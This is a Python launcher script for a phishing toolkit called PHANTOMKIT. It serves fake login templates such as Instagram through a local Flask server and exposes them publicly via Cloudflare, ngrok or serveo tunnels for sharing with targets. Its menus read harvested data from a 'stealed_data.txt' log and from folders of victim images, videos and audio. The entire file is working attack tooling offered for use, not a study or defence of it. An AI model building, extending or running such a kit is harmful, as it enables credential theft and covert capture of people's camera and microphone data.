#!/usr/bin/env python3
import os
import sys
import subprocess
import time
import json
import re
import socket
import requests
from datetime import datetime

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
TEMPLATES_DIR = os.path.join(BASE_DIR, 'templates')
DATA_DIR = os.path.join(BASE_DIR, 'data')
LOG_FILE = os.path.join(DATA_DIR, 'stealed_data.txt')
STATE_FILE = os.path.join(BASE_DIR, '.current_template')

# ---- COLORS ----
GREEN = "\033[92m"
RED = "\033[91m"
YELLOW = "\033[93m"
BLUE = "\033[94m"
CYAN = "\033[96m"
WHITE = "\033[97m"
RESET = "\033[0m"
BOLD = "\033[1m"

def clear():
    os.system('clear')

def banner():
    clear()
    print(f"""{GREEN}
╔═══════════════════════════════════════════════════════════╗
║  {BOLD}PHANTOMKIT v2.0 — THE UNKNOWN HACKER{RESET}{GREEN}              ║
║  {BOLD}DEV: VYOMRATHOD{RESET}{GREEN}                                    ║
╚═══════════════════════════════════════════════════════════╝
{RESET}""")

def get_current_template():
    if os.path.exists(STATE_FILE):
        with open(STATE_FILE, 'r') as f:
            return f.read().strip()
    return "instagram"

def set_current_template(name):
    with open(STATE_FILE, 'w') as f:
        f.write(name)
    # Also tell Flask via API
    try:
        requests.get(f"http://localhost:8080/set_template/{name}", timeout=2)
    except:
        pass

def list_templates():
    if not os.path.exists(TEMPLATES_DIR):
        os.makedirs(TEMPLATES_DIR)
        return []
    return [f.replace('.html', '') for f in os.listdir(TEMPLATES_DIR) if f.endswith('.html')]

def show_status():
    templates = list_templates()
    current = get_current_template()
    log_count = 0
    if os.path.exists(LOG_FILE):
        with open(LOG_FILE, 'r') as f:
            log_count = sum(1 for line in f if line.startswith('{'))
    
    print(f"{CYAN}📡 Current Template:{RESET} {BOLD}{current}{RESET}")
    print(f"{CYAN}📊 Total Captures:{RESET} {log_count}")
    print(f"{CYAN}📁 Templates Available:{RESET} {len(templates)}")
    
    # Check if server is running
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        result = sock.connect_ex(('127.0.0.1', 8080))
        sock.close()
        if result == 0:
            print(f"{CYAN}🟢 Server Status:{RESET} {GREEN}Running on port 8080{RESET}")
        else:
            print(f"{CYAN}🟡 Server Status:{RESET} {YELLOW}Not running (start with option 11){RESET}")
    except:
        print(f"{CYAN}🟡 Server Status:{RESET} {YELLOW}Unknown{RESET}")
    
    # Check tunnel
    tunnel_file = os.path.join(BASE_DIR, '.tunnel_url')
    if os.path.exists(tunnel_file):
        with open(tunnel_file, 'r') as f:
            url = f.read().strip()
            print(f"{CYAN}🌐 Tunnel:{RESET} {GREEN}{url}{RESET}")
    else:
        print(f"{CYAN}🌐 Tunnel:{RESET} {RED}Offline{RESET}")
    print("")

def menu():
    banner()
    show_status()
    print(f"{YELLOW}┌─────────────────────────────────────────────┐{RESET}")
    print(f"{YELLOW}│  {WHITE}1{RESET} │ Select Template                          │{RESET}")
    print(f"{YELLOW}│  {WHITE}2{RESET} │ Start Tunnel (Cloudflare)                │{RESET}")
    print(f"{YELLOW}│  {WHITE}3{RESET} │ Start Tunnel (Ngrok)                     │{RESET}")
    print(f"{YELLOW}│  {WHITE}4{RESET} │ Start Tunnel (Serveo)                    │{RESET}")
    print(f"{YELLOW}│  {WHITE}5{RESET} │ Start Tunnel (Local Only)                │{RESET}")
    print(f"{YELLOW}│  {WHITE}6{RESET} │ Stop Tunnel                             │{RESET}")
    print(f"{YELLOW}│  {WHITE}7{RESET} │ View Logs                               │{RESET}")
    print(f"{YELLOW}│  {WHITE}8{RESET} │ View Captured Images                    │{RESET}")
    print(f"{YELLOW}│  {WHITE}9{RESET} │ View Captured Videos                    │{RESET}")
    print(f"{YELLOW}│  {WHITE}10{RESET}│ View Captured Audio                     │{RESET}")
    print(f"{YELLOW}│  {WHITE}11{RESET}│ Start Flask Server                      │{RESET}")
    print(f"{YELLOW}│  {WHITE}12{RESET}│ Show Link to Share                      │{RESET}")
    print(f"{YELLOW}│  {WHITE}0{RESET} │ Exit                                    │{RESET}")
    print(f"{YELLOW}└─────────────────────────────────────────────┘{RESET}")
    print("")

def select_template():
    templates = list_templates()
    if not templates:
        print(f"{RED}❌ No templates found in {TEMPLATES_DIR}/{RESET}")
        input("\nPress Enter to continue...")
        return
    
    clear()
    banner()
    print(f"{CYAN}📸 Available Templates:{RESET}\n")
    for i, t in enumerate(templates, 1):
        current = " ← CURRENT" if t == get_current_template() else ""
        print(f"  {WHITE}{i}{RESET}. {t}{current}")
    print(f"  {WHITE}0{RESET}. Back")
    print("")
    
    try:
        choice = int(input(f"{YELLOW}Select template: {RESET}"))
        if choice == 0:
            return
        if 1 <= choice <= len(templates):
            name = templates[choice-1]
            set_current_template(name)
            print(f"{GREEN}✅ Switched to: {name}{RESET}")
            print(f"{YELLOW}📌 Root URL now serves: {name}{RESET}")
            input("\nPress Enter to continue...")
    except ValueError:
        pass

def start_tunnel(tunnel_type):
    tunnel_file = os.path.join(BASE_DIR, '.tunnel_url')
    if os.path.exists(tunnel_file):
        os.remove(tunnel_file)
    
    print(f"{CYAN}🚀 Starting {tunnel_type} tunnel...{RESET}")
    print(f"{YELLOW}⏳ Waiting for URL...{RESET}\n")
    
    try:
        if tunnel_type == "cloudflare":
            process = subprocess.Popen(
                ["cloudflared", "tunnel", "--url", "http://localhost:8080"],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                bufsize=1
            )
            for line in iter(process.stdout.readline, ''):
                print(line, end='')
                match = re.search(r'https://[a-zA-Z0-9\-]+\.trycloudflare\.com', line)
                if match:
                    url = match.group(0)
                    with open(tunnel_file, 'w') as f:
                        f.write(url)
                    print(f"\n{GREEN}✅ Public URL: {url}{RESET}")
                    print(f"{CYAN}📌 Share: {url}/ (root = {get_current_template()}){RESET}")
                    return process
        
        elif tunnel_type == "ngrok":
            process = subprocess.Popen(
                ["ngrok", "http", "8080"],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                bufsize=1
            )
            time.sleep(4)
            try:
                import requests
                resp = requests.get("http://localhost:4040/api/tunnels")
                if resp.status_code == 200:
                    data = resp.json()
                    if data.get('tunnels'):
                        url = data['tunnels'][0]['public_url']
                        with open(tunnel_file, 'w') as f:
                            f.write(url)
                        print(f"\n{GREEN}✅ Public URL: {url}{RESET}")
                        print(f"{CYAN}📌 Share: {url}/ (root = {get_current_template()}){RESET}")
            except:
                print(f"{YELLOW}⚠️ Could not auto-detect ngrok URL. Check http://localhost:4040{RESET}")
            return process
        
        elif tunnel_type == "serveo":
            process = subprocess.Popen(
                ["ssh", "-R", "80:localhost:8080", "serveo.net"],
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                bufsize=1
            )
            for line in iter(process.stdout.readline, ''):
                print(line, end='')
                match = re.search(r'https://[a-zA-Z0-9\-]+\.serveo\.net', line)
                if match:
                    url = match.group(0)
                    with open(tunnel_file, 'w') as f:
                        f.write(url)
                    print(f"\n{GREEN}✅ Public URL: {url}{RESET}")
                    print(f"{CYAN}📌 Share: {url}/ (root = {get_current_template()}){RESET}")
                    return process
        
        elif tunnel_type == "local":
            url = "http://localhost:8080"
            with open(tunnel_file, 'w') as f:
                f.write(url)
            print(f"{GREEN}✅ Local URL: {url}{RESET}")
            print(f"{CYAN}📌 Share: {url}/ (root = {get_current_template()}){RESET}")
            input("\nPress Enter to continue...")
            return
        
        print(f"\n{YELLOW}⚠️ Could not auto-detect URL. Check terminal output above.{RESET}")
        input("\nPress Enter to continue...")
        
    except FileNotFoundError:
        print(f"{RED}❌ {tunnel_type} not installed.{RESET}")
        if tunnel_type == "cloudflare":
            print(f"   Install: pkg install cloudflared")
        elif tunnel_type == "ngrok":
            print(f"   Install: pkg install ngrok")
        elif tunnel_type == "serveo":
            print(f"   Install: pkg install openssh")
        input("\nPress Enter to continue...")
    except Exception as e:
        print(f"{RED}❌ Error: {e}{RESET}")
        input("\nPress Enter to continue...")

def stop_tunnel():
    tunnel_file = os.path.join(BASE_DIR, '.tunnel_url')
    if os.path.exists(tunnel_file):
        os.remove(tunnel_file)
        print(f"{GREEN}✅ Tunnel stopped{RESET}")
    else:
        print(f"{YELLOW}⚠️ No tunnel running{RESET}")
    input("\nPress Enter to continue...")

def view_logs():
    if not os.path.exists(LOG_FILE):
        print(f"{RED}❌ No logs found{RESET}")
        input("\nPress Enter to continue...")
        return
    
    clear()
    banner()
    print(f"{CYAN}📜 Last 20 Captures:{RESET}\n")
    with open(LOG_FILE, 'r') as f:
        lines = f.readlines()
        content = ''.join(lines[-120:])
        print(content if content else "No entries yet")
    print(f"\n{YELLOW}Full log: {LOG_FILE}{RESET}")
    input("\nPress Enter to continue...")

def view_media(folder, label):
    path = os.path.join(DATA_DIR, folder)
    if not os.path.exists(path) or not os.listdir(path):
        print(f"{RED}❌ No {label} found{RESET}")
        input("\nPress Enter to continue...")
        return
    
    clear()
    banner()
    print(f"{CYAN}📁 {label} ({path}):{RESET}\n")
    files = sorted(os.listdir(path), reverse=True)
    for f in files[:20]:
        size = os.path.getsize(os.path.join(path, f))
        print(f"  📄 {f} ({size/1024:.1f} KB)")
    if len(files) > 20:
        print(f"\n  ... and {len(files)-20} more")
    print(f"\n{YELLOW}Full path: {path}{RESET}")
    input("\nPress Enter to continue...")

def show_link():
    current = get_current_template()
    tunnel_file = os.path.join(BASE_DIR, '.tunnel_url')
    
    print(f"{CYAN}📌 Shareable Links:{RESET}")
    print(f"  🌐 Local: http://localhost:8080/")
    print(f"  🌐 Local IP: http://192.168.1.25:8080/ (if on same network)")
    
    if os.path.exists(tunnel_file):
        with open(tunnel_file, 'r') as f:
            url = f.read().strip()
            print(f"  🌐 Tunnel: {GREEN}{url}/{RESET}")
            print(f"\n{CYAN}📸 Current Template: {current}{RESET}")
            print(f"  Full link: {url}/ (root serves {current})")
    else:
        print(f"  🌐 Tunnel: {RED}No active tunnel{RESET}")
        print(f"\n{CYAN}📸 Current Template: {current}{RESET}")
        print(f"  Full link: http://localhost:8080/ (root serves {current})")
    
    input("\nPress Enter to continue...")

def start_server():
    print(f"{CYAN}🚀 Starting Flask server...{RESET}")
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        result = sock.connect_ex(('127.0.0.1', 8080))
        if result == 0:
            print(f"{YELLOW}⚠️ Server already running on port 8080{RESET}")
            input("\nPress Enter to continue...")
            return
        sock.close()
        
        subprocess.Popen(["python", "app.py"], stdout=subprocess.PIPE, stderr=subprocess.PIPE)
        print(f"{GREEN}✅ Server started on http://localhost:8080{RESET}")
        time.sleep(2)
        print(f"{CYAN}📌 Root serves: {get_current_template()}{RESET}")
        print(f"{CYAN}📌 Admin: http://localhost:8080/admin{RESET}")
    except Exception as e:
        print(f"{RED}❌ Failed to start server: {e}{RESET}")
    input("\nPress Enter to continue...")

# ---- MAIN ----
def main():
    while True:
        menu()
        try:
            choice = input(f"{YELLOW}Enter choice: {RESET}").strip()
            if choice == "0":
                print(f"{GREEN}👋 Exiting...{RESET}")
                sys.exit(0)
            elif choice == "1":
                select_template()
            elif choice == "2":
                start_tunnel("cloudflare")
            elif choice == "3":
                start_tunnel("ngrok")
            elif choice == "4":
                start_tunnel("serveo")
            elif choice == "5":
                start_tunnel("local")
            elif choice == "6":
                stop_tunnel()
            elif choice == "7":
                view_logs()
            elif choice == "8":
                view_media("victim_pics", "Images")
            elif choice == "9":
                view_media("victim_videos", "Videos")
            elif choice == "10":
                view_media("victim_sounds", "Audio")
            elif choice == "11":
                start_server()
            elif choice == "12":
                show_link()
            else:
                print(f"{RED}❌ Invalid choice{RESET}")
                time.sleep(1)
        except KeyboardInterrupt:
            print(f"\n{GREEN}👋 Exiting...{RESET}")
            sys.exit(0)
        except Exception as e:
            print(f"{RED}❌ Error: {e}{RESET}")
            input("\nPress Enter to continue...")

if __name__ == "__main__":
    main()